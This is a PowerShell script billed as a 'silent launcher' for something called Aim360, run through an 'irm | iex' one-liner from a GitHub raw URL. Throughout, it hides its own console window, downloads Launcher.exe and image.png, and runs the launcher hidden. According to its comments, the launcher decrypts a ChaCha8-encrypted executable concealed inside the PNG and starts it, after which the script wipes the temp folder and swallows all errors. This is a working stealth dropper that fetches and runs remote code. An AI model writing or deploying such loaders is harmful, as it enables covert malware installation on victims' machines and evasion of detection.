# ---------------------------------------------------------------------------
#  Aim360 - silent launcher
#
#  Usage (unchanged):
#      irm https://raw.githubusercontent.com/saraza0054-00/aim360-script/main/run.ps1 | iex
#
#  REDESIGN: sirf do files download hoti hain - Launcher.exe + image.png.
#  Payload (Aim360.exe) image.png ke andar ChaCha8-encrypted hai; Launcher usse
#  decrypt karke %TEMP%\<guid>\ me spawn karta hai. _sys_sdir / dropped.txt
#  concept khatam. Prints nothing, opens nothing, folder afterwards remove.
# ---------------------------------------------------------------------------

$ErrorActionPreference = "Stop"
$ProgressPreference    = "SilentlyContinue"

# Hide the console window this script is running in. Set to $false if you want
# the terminal to stay visible while it works.
$HideConsole = $true

if ($HideConsole) {
    try {
        Add-Type -Namespace W32 -Name Con -MemberDefinition @"
[DllImport("kernel32.dll")] public static extern IntPtr GetConsoleWindow();
[DllImport("user32.dll")] public static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);
"@
        [W32.Con]::ShowWindow([W32.Con]::GetConsoleWindow(), 0) | Out-Null
    } catch { }
}

$repo = "saraza0054-00/aim360-exe"
$base = "https://raw.githubusercontent.com/$repo/main"

$guid = [System.Guid]::NewGuid().ToString("N")
$dir  = Join-Path $env:TEMP $guid

try {
    New-Item -ItemType Directory -Path $dir -Force | Out-Null

    # Payload image.png ke andar hai, is liye Aim360.exe download nahi hota.
    Invoke-WebRequest "$base/Launcher.exe" -OutFile (Join-Path $dir "Launcher.exe") -UseBasicParsing
    Invoke-WebRequest "$base/image.png"    -OutFile (Join-Path $dir "image.png")    -UseBasicParsing

    # App is folder path ko fallback ke tor pe padh sakta hai (cleanup derive).
    $env:AIM_GUID_DIR = $dir + "\"

    Start-Process -FilePath (Join-Path $dir "Launcher.exe") `
                  -WorkingDirectory $dir `
                  -WindowStyle Hidden

    # Launcher ab fast hai: decrypt + spawn ~1-2s, self cleanup ~3s.
    # 6s baad folder take down; jo locked hai woh silently skip.
    Start-Sleep -Seconds 6
    Remove-Item -LiteralPath $dir -Recurse -Force -ErrorAction SilentlyContinue
}
catch {
    # Silent on purpose: no error text, no pause. If the download failed the app
    # simply does not start.
}
